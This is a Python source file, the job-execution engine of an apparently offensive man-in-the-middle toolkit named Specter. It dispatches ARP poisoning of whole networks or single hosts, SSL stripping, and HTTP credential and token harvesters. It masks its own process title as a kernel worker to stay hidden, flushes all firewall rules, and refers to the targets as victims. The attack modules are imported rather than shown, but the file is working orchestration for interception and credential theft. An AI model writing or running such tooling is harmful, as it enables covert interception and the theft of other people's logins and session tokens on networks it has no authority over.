"""
mitmserver.py — Job execution engine for Specter.

Polls the database for active/inactive jobs and manages their OS processes.
Jobs are never exec'd as code strings — they are dispatched via a typed
JOB_DISPATCH table that maps a key to a concrete callable.

Run this as a background process; the GUI server is started separately.

Stealth: the process title is masked via setproctitle so `ps aux` on the
operator machine shows a benign kernel-worker name instead of "mitmserver.py".
"""
import atexit
import logging
import os
import signal
import subprocess
import sys
import time

# ── Process title masking ─────────────────────────────────────────────────────
try:
    import setproctitle
    setproctitle.setproctitle("kworker/u8:1")
except ImportError:
    pass

# ── Path / config ─────────────────────────────────────────────────────────────
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import config
from lib.dbmgr import dbmgr
from lib.feeds import rawPacket
from lib.metafeeds import sslstrip, mitmproxyInteractive
from lib.consumers import harvester, tokenHarvester
from lib.vectors import arpPoison

# ── Logging ───────────────────────────────────────────────────────────────────
logging.basicConfig(
    level=getattr(logging, config.LOG_LEVEL, logging.INFO),
    format="%(asctime)s  %(levelname)-8s  %(name)s  %(message)s",
    handlers=[
        logging.FileHandler(config.LOG_FILE),
        logging.StreamHandler(sys.stdout),
    ],
)
logger = logging.getLogger(__name__)

# ── Job dispatch table ────────────────────────────────────────────────────────
# Maps CmdKey (stored in Jobs.CmdKey) → callable(args: str) → pid: int
# To add a new module: add an entry here. Never use exec().

JOB_DISPATCH: dict = {
    "rawPacket.portProxy":          lambda args: rawPacket().portProxy(args)      or 0,
    "sslstrip.proxy":               lambda args: sslstrip().proxy(args),
    "mitmproxyInteractive.start":   lambda args: mitmproxyInteractive().start(args or "8081"),
    "harvester.httpHarvester":      lambda args: harvester().httpHarvester(args),
    "harvester.tokenHarvester":     lambda args: tokenHarvester().start(args or "10001"),
    "arpPoison.poisonAll":          lambda args: arpPoison().poisonAll(args),
    "arpPoison.poisonHost":         lambda args: arpPoison().poisonHost(args),
    "arpPoison.rearpNetwork":       lambda args: arpPoison().rearpNetwork(args),
}

# ── In-memory PID registry ────────────────────────────────────────────────────
# job_id → subprocess PID (supplements what is stored in the DB)
_running_pids: dict[int, int] = {}


def _flush_iptables() -> None:
    """Reset iptables to a clean ACCEPT state."""
    rules = [
        ["iptables", "-F"],
        ["iptables", "-X"],
        ["iptables", "-t", "nat", "-F"],
        ["iptables", "-t", "nat", "-X"],
        ["iptables", "-t", "mangle", "-F"],
        ["iptables", "-t", "mangle", "-X"],
        ["iptables", "-P", "INPUT",   "ACCEPT"],
        ["iptables", "-P", "FORWARD", "ACCEPT"],
        ["iptables", "-P", "OUTPUT",  "ACCEPT"],
    ]
    for cmd in rules:
        subprocess.run(cmd, capture_output=True)
    logger.info("iptables flushed")


def _start_job(job: dict) -> None:
    """Invoke the handler for *job* and record its PID."""
    job_id  = job["ID"]
    cmd_key = job.get("CmdKey", "")
    cmd_args = job.get("CmdArgs", "") or ""

    handler = JOB_DISPATCH.get(cmd_key)
    if handler is None:
        logger.error("Unknown CmdKey '%s' for job #%d '%s' — skipping", cmd_key, job_id, job["Name"])
        dbmgr().set_job_active(job_id, False)   # deactivate so we don't retry forever
        return

    try:
        pid = handler(cmd_args)
        _running_pids[job_id] = pid
        dbmgr().set_job_enabled(job_id, enabled=True, pid=pid)
        logger.info("Job #%d '%s' started  (PID %s)", job_id, job["Name"], pid)
    except Exception as exc:
        logger.exception("Failed to start job #%d '%s': %s", job_id, job["Name"], exc)
        dbmgr().set_job_active(job_id, False)


def _stop_job(job: dict) -> None:
    """Terminate the OS process for *job* and update the database."""
    job_id = job["ID"]
    pid    = _running_pids.pop(job_id, None) or job.get("PID")

    if pid:
        try:
            os.kill(pid, signal.SIGTERM)
            logger.info("Job #%d '%s' stopped (PID %d sent SIGTERM)", job_id, job["Name"], pid)
        except ProcessLookupError:
            logger.warning("Job #%d PID %d already gone", job_id, pid)
        except PermissionError:
            logger.error("No permission to kill PID %d for job #%d", pid, job_id)
    else:
        logger.warning("Job #%d '%s' has no tracked PID", job_id, job["Name"])

    dbmgr().set_job_enabled(job_id, enabled=False)


def _cleanup_all() -> None:
    """atexit handler — stop every running job and restore the network."""
    logger.info("Cleaning up — stopping all running jobs…")
    db   = dbmgr()
    jobs = db.get_jobs()
    for job in jobs:
        if job.get("Enabled"):
            _stop_job(job)

    # Re-ARP the network so victims regain connectivity
    try:
        gateway = db.get_setting("gateway")
        if gateway:
            arpPoison().rearpNetwork(gateway)
    except Exception as exc:
        logger.warning("Could not re-ARP network on exit: %s", exc)

    logger.info("Cleanup complete. Happy hacking!")


# ── Main loop ─────────────────────────────────────────────────────────────────

def main() -> None:
    logger.info("Specter MITM engine starting…")
    _flush_iptables()
    atexit.register(_cleanup_all)

    def _handle_sigint(sig, frame):
        logger.info("Interrupt received, shutting down…")
        sys.exit(0)

    signal.signal(signal.SIGINT,  _handle_sigint)
    signal.signal(signal.SIGTERM, _handle_sigint)

    while True:
        try:
            jobs = dbmgr().get_jobs()
        except Exception as exc:
            logger.error("DB error in main loop: %s", exc)
            time.sleep(config.JOB_POLL_INTERVAL)
            continue

        for job in jobs:
            job_id  = job["ID"]
            active  = job["Active"]
            enabled = job["Enabled"]

            # Should be running but isn't yet → start it
            if active == 1 and enabled == 0:
                logger.info("Starting new job #%d '%s'", job_id, job["Name"])
                _start_job(job)

            # Should be stopped but is still running → stop it
            elif active == 0 and enabled == 1:
                logger.info("Stopping job #%d '%s'", job_id, job["Name"])
                _stop_job(job)

        time.sleep(config.JOB_POLL_INTERVAL)


if __name__ == "__main__":
    main()
